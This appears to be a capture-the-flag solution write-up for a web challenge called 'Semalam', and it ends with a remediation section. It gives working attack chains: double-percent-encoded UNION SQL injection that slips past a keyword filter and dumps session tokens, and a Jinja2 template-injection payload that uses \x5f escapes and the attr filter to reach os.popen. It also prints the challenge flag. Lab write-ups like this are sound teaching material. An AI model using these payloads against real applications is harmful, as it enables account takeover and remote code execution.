# Semalam — Solution

**Flag:** `HackToday26{d0ubl3_d3c0d3_un10n_t0_j1nj4_rc3}`

Three bugs, chained:

| # | Bug | Location | Impact |
|---|---|---|---|
| 1 | Double URL-decoding after the filter runs | `app.py` → `api_search()` | Filter bypass |
| 2 | SQL injection via f-string query | `app.py` → `api_search()` | Dump the `users` table |
| 3 | Jinja2 SSTI with a weak blacklist | `app.py` → `admin_render()` | RCE → read `/flag` |

An automated solve is in [`solve.py`](solve.py):

```bash
python3 solution/solve.py http://127.0.0.1:8000
```

---

## Step 0 — Reconnaissance

The landing page advertises the mobile API:

```
GET /api/notes/search?q=<title>
```

and `/robots.txt` points at `/admin` and `/admin/render`. A normal search works:

```bash
curl -s 'http://127.0.0.1:8000/api/notes/search?q=Welcome' | jq .
```

```json
{
  "query": "Welcome",
  "count": 1,
  "results": [
    {"id": 1, "title": "Welcome to Semalam", "body": "...", "author": "admin"}
  ]
}
```

The seeded notes are authored by `admin`, `budi` and `sari`. `/admin` exists but
`GET /admin` returns `401` (no cookie) or `403` (non-admin cookie).

---

## Step 1 — The filter, and why it can be beaten

Reading `challenge/waf.py`, the filter lowercases the value and rejects any of a
long list of substrings — `union`, `select`, `from`, `--`, `or`, `and`, `=`, and
so on. Sending an obvious injection:

```bash
curl -s "http://127.0.0.1:8000/api/notes/search?q=%27%20UNION%20SELECT%201--%20-"
```

```json
{"error":"request blocked by request filter","reason":"union"}
```

Now read `challenge/app.py`, `api_search()`:

```python
raw = request.args.get("q", "")

try:
    waf.check(raw)          # <-- (A) filter sees this
except waf.WAFError as exc:
    return jsonify({...}), 403

q = unquote(raw)            # <-- (B) second decode

sql = (
    "SELECT id, title, body, author FROM notes "
    f"WHERE private = 0 AND title LIKE '%{q}%'"      # <-- SQL injection
)
```

Two things are wrong, and they compose:

* The value is interpolated into the statement with an f-string instead of a
  parameterised query, so it is injectable.
* Flask/Werkzeug has **already** URL-decoded the query string once when it built
  `request.args`. The extra `unquote(raw)` decodes it a **second** time — and it
  happens *after* `waf.check()`.

So the filter and the SQL builder look at different strings. Anything the filter
would refuse can be smuggled through as `%XX`; the second decode turns it back
into the real character.

The simplest way to exploit that is to percent-encode the entire payload twice:

```python
def double_encode(payload: str) -> str:
    once = "".join("%%%02X" % byte for byte in payload.encode())  # %20, %27, ...
    return once.replace("%", "%25")      # %2520, %2527, ... (encode the '%')
```

| Stage | Value |
|---|---|
| on the wire | `%257A%257A...%2527%2520%2555%254E%2549%254F%254E...` |
| after Werkzeug's first decode (`raw`) | `%7A%7A...%27%20%55%4E%49%4F%4E...` |
| `waf.check(raw)` | contains no blocked keyword — **passes** |
| after `unquote(raw)` (`q`) | `zzzz' UNION SELECT ...` |

Encoding only the sensitive letters (`%2575nion`, `%2566rom`, `%252d%252d%2520`
for `-- `) works just as well; encoding everything is simply easier to script.

---

## Step 2 — UNION injection → admin session token

The original query returns four columns:

```sql
SELECT id, title, body, author FROM notes WHERE private = 0 AND title LIKE '%<q>%'
```

`users` has five columns (`id, username, password_hash, session_token, role`).
Select the four we care about, and start the payload with a literal that cannot
match any note so the response contains *only* our injected rows:

```
zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -
```

After substitution the statement becomes:

```sql
SELECT id, title, body, author FROM notes
WHERE private = 0 AND title LIKE '%zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -%'
```

`LIKE '%zzzz'` matches nothing, and `-- ` comments out the dangling `%'`.

```bash
PAYLOAD="zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -"
ENCODED=$(python3 -c "
import sys
p = sys.argv[1]
once = ''.join('%%%02X' % b for b in p.encode())
print(once.replace('%', '%25'))
" "$PAYLOAD")

curl -s "http://127.0.0.1:8000/api/notes/search?q=$ENCODED" | jq .
```

```json
{
  "count": 3,
  "results": [
    {"id": 1, "title": "admin", "body": "11af4559...", "author": "kzxrob_dY1XznCyfyfIErrpB..."},
    {"id": 2, "title": "budi",  "body": "9c1f...",     "author": "..."},
    {"id": 3, "title": "sari",  "body": "...",         "author": "..."}
  ]
}
```

Column mapping:

| JSON field | Real column |
|---|---|
| `title` | `username` |
| `body` | `password_hash` |
| `author` | `session_token` |

The session token is the interesting one. Sessions are server-side and stored in
the database, so the `session` cookie is just a lookup key — no signature to
forge, no secret to find. Replay it:

```bash
TOKEN=$(curl -s "http://127.0.0.1:8000/api/notes/search?q=$ENCODED" \
        | jq -r '.results[] | select(.title=="admin") | .author')

curl -s 'http://127.0.0.1:8000/api/me' -H "Cookie: session=$TOKEN" | jq .
```

```json
{"username": "admin", "role": "admin"}
```

We are admin.

> Why not crack the hash? The seeded admin password is `secrets.token_hex(32)`
> hashed with PBKDF2-HMAC-SHA256 at 120 000 iterations — not happening.
> `POST /register` hardcodes `role='user'`, so a fresh account does not help
> either.

---

## Step 3 — SSTI → RCE → `/flag`

`challenge/app.py`, `admin_render()`:

```python
FORBIDDEN_TEMPLATE_CHARS = ("_", ".")

for char in FORBIDDEN_TEMPLATE_CHARS:
    if char in template:
        return jsonify({"error": "template rejected", ...}), 400

rendered = render_template_string(template)
```

`render_template_string` on user input is SSTI. The blacklist rejects `_` (to
block `__globals__`, `__class__`, …) and `.` (to block attribute access or
`request.application`). Two facts make that blacklist useless:

1. **Jinja2 string literals process C-style escapes.** `"\x5f"` is the string
   `"_"`. The literal *characters* in the template are `\`, `x`, `5`, `f` —
   no actual underscore ever appears.
2. **The `attr` filter does attribute access without a dot.**
   `foo|attr("bar")` is `getattr(foo, "bar")`.

Confirm the filter first:

```bash
curl -s -X POST http://127.0.0.1:8000/admin/render \
  -H 'Content-Type: application/json' -H "Cookie: session=$TOKEN" \
  -d '{"template":"{{ \u0027a_b\u0027 }}"}'
```

```json
{"detail":"character '_' is not allowed in previews","error":"template rejected"}
```

Now the bypass. `lipsum` is a global helper Flask registers for every template,
so it is always in scope:

```
{{lipsum|attr("\x5f\x5fglobals\x5f\x5f")}}
```

Jinja decodes the escapes, giving `lipsum.__globals__` — the module globals dict
of `jinja2.utils`, which contains `os` because Jinja's `lipsum` implementation
imports it. Same trick for `__getitem__`, then `attr("popen")` for a shell:

```
{{lipsum|attr("\x5f\x5fglobals\x5f\x5f")
 |attr("\x5f\x5fgetitem\x5f\x5f")("os")
 |attr("popen")("cat /flag")
 |attr("read")()}}
```

```bash
SSTI='{{lipsum|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("os")|attr("popen")("cat /flag")|attr("read")()}}'

curl -s -X POST http://127.0.0.1:8000/admin/render \
  -H 'Content-Type: application/json' -H "Cookie: session=$TOKEN" \
  --data-binary "$(python3 -c 'import json,sys; print(json.dumps({"template": sys.argv[1]}))' "$SSTI")"
```

```json
{"rendered":"HackToday26{d0ubl3_d3c0d3_un10n_t0_j1nj4_rc3}\n"}
```

Done. If the output is empty, the command wrote to stderr only — `popen` does not
capture it. `id` and `ls /` are handy to confirm code execution first.

### Encoding note

If your command contains a literal `_` or `.` (a file path such as
`/tmp/x/flag.txt`), escape it inside the string literal too: `\x5f` and `\x2e`.
Jinja decodes them before the string reaches the shell, and the filter never
sees the forbidden characters. `solve.py` does this automatically via
`jinja_hex_literal()`.

---

## Step 4 — Putting it together

```
recon /api/notes/search
        │
        │  raw value -> waf.check()   (no keywords)
        │  unquote(raw) -> SQL        (real keywords)
        ▼
double-encoded UNION SELECT  ──►  users table  ──►  admin session_token
                                                          │
                                            Cookie: session=<token>
                                                          ▼
                                        /admin/render  (Jinja2)
                                                          │
                          blacklist "_" and "."  ──►  \x5f + |attr  ──►  os.popen
                                                          ▼
                                                       /flag
```

---

## Alternative paths (all accepted)

* Only double-encode the words the filter blocks rather than the whole payload.
* Reach `os` through a different gadget: `cycler|attr("__init__")|attr("__globals__")`,
  `self|attr("__init__")`, `request|attr("application")|attr("__globals__")`, or
  `joiner`/`namespace` — anything that lands on a function's `__globals__`.
* Use `|attr("__getitem__")("os")` or `|attr("popen")` versus
  `|attr("system")` plus a redirect into a readable file.
* Pop a shell with `socket`/`subprocess` instead of `popen`.
* Blind or error-based SQLi instead of `UNION` (slower, still works — the SQL
  error message is returned in the `detail` field).

## Fixing it (for the debrief)

1. Delete the filter. Use parameterised queries:
   `conn.execute("... WHERE title LIKE ?", (f"%{q}%",))`.
2. Do not call `unquote()` on data that a web framework has already decoded.
3. Never `render_template_string()` user input. `render_template()` with fixed
   templates; if users need formatting, use `SandboxedEnvironment`.
4. Do not store raw session tokens in a readable table — hash them, and use a
   framework session implementation with signing.
5. A blacklist of two characters is not a security boundary.
